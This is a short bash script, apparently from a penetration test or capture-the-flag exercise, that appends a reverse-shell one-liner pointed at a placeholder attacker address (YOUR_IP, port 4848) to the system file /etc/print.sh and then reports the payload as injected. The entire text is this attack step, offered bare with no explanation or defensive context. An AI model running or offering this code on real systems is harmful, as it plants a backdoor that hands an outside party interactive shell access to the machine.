#!/bin/bash
echo "bash -i >& /dev/tcp/YOUR_IP/4848 0>&1" >> /etc/print.sh
echo "[+] Payload injected."
